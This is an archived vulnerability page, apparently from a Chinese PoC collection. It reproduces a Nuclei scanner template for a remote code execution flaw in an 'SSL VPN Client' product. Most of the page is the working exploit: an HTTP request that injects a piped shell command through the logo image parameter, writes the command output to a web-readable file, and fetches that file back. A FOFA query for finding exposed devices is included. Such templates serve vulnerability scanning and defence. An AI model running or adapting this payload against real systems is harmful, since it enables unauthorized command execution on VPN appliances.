---
title: 'sslvpn-client-rce: SSL VPN Client - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SSL VPN Client
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sslvpn-client-rce.yaml
biupoc_url: https://poc.biu.life/ti/GT6IS8gq5YCBSrGoi2yGeVX7I800g8nR4JTkOfJCeqUwyju7OIiqYEa7_zo26aXw9MkcV4AzDQMtPIlsQgZys3tMtROFNoLZ795Sc0oj
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
- https://stack.chaitin.com/poc/detail/4755
- https://s4e.io/tools/ssl-vpn-client-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sslvpn-client-rce.yaml
---

# sslvpn-client-rce: SSL VPN Client - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GT6IS8gq5YCBSrGoi2yGeVX7I800g8nR4JTkOfJCeqUwyju7OIiqYEa7_zo26aXw9MkcV4AzDQMtPIlsQgZys3tMtROFNoLZ795Sc0oj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SSL VPN Client
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SSL VPN Client is vulnerable to RCE.

## PoC

```yaml
id: sslvpn-client-rce

info:
  name: SSL VPN Client - Remote Code Execution
  author: DhiyaneshDK
  severity: critical
  description: SSL VPN Client is vulnerable to RCE.
  reference:
    - https://github.com/server2565543706/Poc/blob/master/POC/anquantongsha.py
    - https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/security_products_rce.py
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="/webui/images/default/default/alert_close.jpg"
  tags: sslvpn,rce,intrusive,vuln
variables:
  filename: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        GET /sslvpn/sslvpn_client.php?client=logoImg&img=%20/tmp|echo%20%60id%60%20|tee%20/usr/local/webui/sslvpn/{{filename}}.txt HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /sslvpn/{{filename}}.txt HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body_2
        regex:
          - 'uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)'

      - type: word
        part: header_2
        words:
          - 'text/plain'
# digest: 4a0a00473045022043a2d613fd68dd02fa90bc9b2982101c9023023085376c8ff359aa9329ae4e830221009b245225cf87f5c71e59bf847734327994fad5180c1830421ba1a9e3805844a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sslvpn-client-rce-ssl-vpn-client-remote-code-execution.yaml`](../../pocs/2025/2025_sslvpn-client-rce-ssl-vpn-client-remote-code-execution.yaml)


## 参考链接

- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
- https://stack.chaitin.com/poc/detail/4755
- https://s4e.io/tools/ssl-vpn-client-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sslvpn-client-rce.yaml
